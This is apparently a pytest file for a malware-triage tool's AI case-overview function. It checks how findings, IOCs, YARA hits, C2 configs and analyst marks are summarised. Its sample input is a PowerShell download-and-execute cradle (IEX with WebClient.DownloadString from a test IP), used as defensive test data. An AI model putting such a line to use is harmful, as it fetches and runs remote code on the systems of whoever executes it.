"""``get_case_overview``: the essentials of a whole case in one bounded answer."""

from __future__ import annotations

import base64
import io
import json
import sys
from pathlib import Path
from typing import Any

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))
from test_js_techniques import _ms

from docutracex import ai_overview, ai_tools, analyze, cases, marks
from docutracex.config import settings
from docutracex.dynamic import queue
from docutracex.storage import CasePaths, read_json, write_json

TRACE = json.loads((Path(__file__).parent / "data" / "dynamic" / "speakeasy_inert_exe.json").read_text())


def _case(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, data: bytes, name: str) -> tuple[str, CasePaths]:
    monkeypatch.setattr(settings, "cases_dir", tmp_path / "cases")
    monkeypatch.setenv("DOCUTRACEX_AUTO_MODULES", "")            # as in the app: YARA, ML and C2 only when asked
    m = cases.create_case(io.BytesIO(data), name, cases_dir=settings.cases_dir)
    analyze.analyze_case(settings.cases_dir / m["analysis_id"])
    return m["analysis_id"], CasePaths(m["analysis_id"])


def _size(o: Any) -> int:
    return len(json.dumps(o, ensure_ascii=False, default=str))


SCRIPT = (b"$u = 'http://198.51.100.23/factura.ps1'\n"
          b"IEX (New-Object Net.WebClient).DownloadString($u)\n")


def test_a_script_what_it_does_and_what_is_missing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, _paths = _case(tmp_path, monkeypatch, SCRIPT, "factura.ps1")
    r = ai_tools.run_tool("get_case_overview", {"case_id": cid})
    assert r["case"]["file"] == "factura.ps1" and r["findings"]["by_severity"]["high"] >= 1
    assert r["findings"]["top"][0]["severity"] == "high" and any(t.startswith("T1") for t in r["findings"]["attack"])
    assert [d["url"] for d in r["downloads"]["items"]] == ["http://198.51.100.23/factura.ps1"]
    assert "http://198.51.100.23/factura.ps1" in {i["value"] for i in r["iocs"]["url"]}
    said = " ".join(r["not_run"])
    assert all(x in said for x in ("C2", "YARA", "Machine Learning", "reputation", "network checks", "dynamic"))
    assert set(r["go_deeper"]) == {k for k in r if k in ai_overview.PARTS and k != "case"}


def test_nothing_found_is_said_as_such(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, _paths = _case(tmp_path, monkeypatch, b"Acta de la reunion\n", "nota.txt")
    r = ai_tools.get_case_overview(cid)
    assert "stages" not in r and "c2" not in r and r["not_run"]
    assert not any(x.startswith("network checks") for x in r["not_run"])        # no indicator to check
    assert "error" in ai_tools.run_tool("get_case_overview", {"case_id": "no-existe"})


def test_the_analysts_marks_count(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, paths = _case(tmp_path, monkeypatch, SCRIPT, "factura.ps1")
    before = ai_tools.get_case_overview(cid)["findings"]
    fs = marks.case_findings(paths)
    gone, kept = fs[0], next(f for f in fs if f["rule"] != fs[0]["rule"])
    for f in fs:
        if f["rule"] == gone["rule"] and f["source"] == gone["source"]:
            marks.set_mark(paths, f["id"], "false_positive")
    marks.set_mark(paths, kept["id"], "true_positive", "descarga confirmada")
    after = ai_tools.get_case_overview(cid)["findings"]
    assert after["total"] < before["total"] and after["marks"]["true_positive"] == 1
    assert (gone["source"], gone["rule"]) not in {(g["source"], g["rule"]) for g in after["top"]}
    if kept["severity"] in ("high", "medium"):
        g = next(g for g in after["top"] if (g["source"], g["rule"]) == (kept["source"], kept["rule"]))
        assert g["confirmed_by_analyst"] and g["comment"] == "descarga confirmada"


def test_every_part_of_a_case_with_everything(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, paths = _case(tmp_path, monkeypatch, _ms().dynamic_inert_exe(), "factura.exe")
    queue.save(paths, "task-0001", read_json(paths.manifest)["original"]["stored_path"], {
        "state": "done", "kind": "pe", "distro": "x", "image": {"sha256": "ab" * 32}, "error": "", "stderr": "", "log": [],
        "result": dict(TRACE, dropped_zip_b64=base64.b64encode(b"").decode())})
    write_json(paths.subresult("c2"), {"objects_scanned": 1, "configs": [
        {"family": "Ejemplo", "c2": ["203.0.113.9:443"], "confidence": "high", "object": "factura.exe"}],
        "dynamic": [{"object": "etapa.bin", "role": "payload", "family": "Otra"}],
        "protected": [{"object": "x.exe", "protectors": [{"name": "VMProtect"}]}]})
    write_json(paths.subresult("yara"), {"rule_count": 2, "files_scanned": 1, "scanned": [
        {"file": "factura.exe", "matches": [{"rule": "Regla_Factura", "meta": {"description": "prueba"}}]}]})
    write_json(paths.subresult("ml"), {"items": [{"label": "a.exe", "score": 0.1}, {"label": "b.exe", "score": 0.97}]})
    write_json(paths.subresult("netcheck"), {"checks": [{"kind": "url", "target": "http://pagos.example/", "findings": [
        {"severity": "high", "rule": "phishing_form", "detail": "pide la clave"}]}]})
    r = ai_tools.get_case_overview(cid)
    assert r["c2"]["configs"][0]["c2"] == ["203.0.113.9:443"] and r["c2"]["protected"][0]["by"] == ["VMProtect"]
    assert r["c2"]["needs_dynamic_analysis"][0]["family"] == "Otra"
    assert r["yara"]["hits"][0]["rule"] == "Regla_Factura" and r["ml"]["items"][0]["object"] == "b.exe"
    assert "phishing_form" in r["network_checks"]["checks"][0]["findings"][0]
    assert r["dynamic"]["runs"][0]["highlights"] and any(i.get("seen_in_emulation") for i in r["iocs"]["url"])
    assert [x.split(" (")[0] for x in r["not_run"]] == ["reputation lookup"]


def test_it_stays_short_whatever_the_case(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, paths = _case(tmp_path, monkeypatch, SCRIPT, "factura.ps1")
    long = "x" * 5000
    write_json(paths.subresult("findings"), {"findings": [
        {"id": f"f{n}", "severity": "high", "source": "prueba", "rule": f"regla_{n}", "detail": f"T1105 {long}", "location": long,
         "evidence": long} for n in range(1500)]})
    write_json(paths.subresult("iocs"), {"iocs": [{"type": t, "value": f"http://{n}.example/{long}", "count": 1, "occurrences": []}
                                                  for n in range(800) for t in ("url", "domain", "ipv4", "email")]})
    node = {"filename": long, "kind": "script", "sha256": "ab" * 32, "recipe": [long] * 5, "findings": [{"severity": "high"}]}
    write_json(paths.subresult("nested"), {"tree": [dict(node, children=[dict(node)]) for _ in range(600)]})
    with ai_tools.paged():                                       # as the MCP server calls it
        r = ai_tools.get_case_overview(cid)
    assert _size(r) <= ai_overview.MAX_OVERVIEW and _size(ai_tools.get_case_overview(cid)) == _size(r)
    assert r["findings"]["total"] == 1500 and r["findings"]["top_not_shown"] == 1500 - len(r["findings"]["top"])
    assert r["stages"]["total"] == 1200 and r["iocs"]["by_type"]["url"] == 800


def test_a_part_that_fails_does_not_hide_the_rest(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, paths = _case(tmp_path, monkeypatch, SCRIPT, "factura.ps1")
    write_json(paths.subresult("yara"), {"scanned": "algo que no es una lista"})
    r = ai_tools.get_case_overview(cid)
    assert r["findings"]["total"] and any("yara: could not be summarised" in p for p in r["problems"])
    assert not any(x.startswith("YARA") for x in r["not_run"])                  # it was run: it is not "missing"


def test_whole_reads_inside_an_mcp_page_are_whole() -> None:
    with ai_tools.paged():
        with ai_tools.no_limits():
            page, meta = ai_tools._page(["x" * 30000] * 5)
            assert len(page) == 5 and meta["next_offset"] is None
        assert ai_tools._page(["x" * 30000] * 5)[1]["next_offset"] == 1


def test_the_tools_it_points_at_exist() -> None:
    import re
    tools = set(ai_tools.TOOLS)
    for part, (_fn, said) in ai_overview.PARTS.items():
        named = re.findall(r"\b(?:get|list|query|search|read|case)_\w+", said)
        assert named and set(named) <= tools, (part, said)


def test_a_yara_rule_loaded_from_several_files_counts_its_objects_once(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cid, paths = _case(tmp_path, monkeypatch, SCRIPT, "factura.ps1")
    def hit(rule: str, ns: str) -> dict:
        return {"rule": rule, "namespace": ns, "meta": {}}
    write_json(paths.subresult("yara"), {"rule_count": 5, "files_scanned": 2, "scanned": [
        {"file": "factura.exe", "stored_path": "original/factura.exe", "matches": [
            hit("PE_File", "a"), hit("PE_File", "b"), hit("PE_File", "c"), hit("Solo_Una", "a")]},
        {"file": "etapa.bin", "stored_path": "extracted/etapa.bin", "matches": [hit("PE_File", "a"), hit("PE_File", "b")]}]})
    y = ai_tools.get_case_overview(cid)["yara"]
    assert y["files_scanned"] == 2 and y["rules_hit"] == 2
    assert [(h["rule"], h["objects"], h.get("rule_files")) for h in y["hits"]] == [("PE_File", 2, 3), ("Solo_Una", 1, None)]
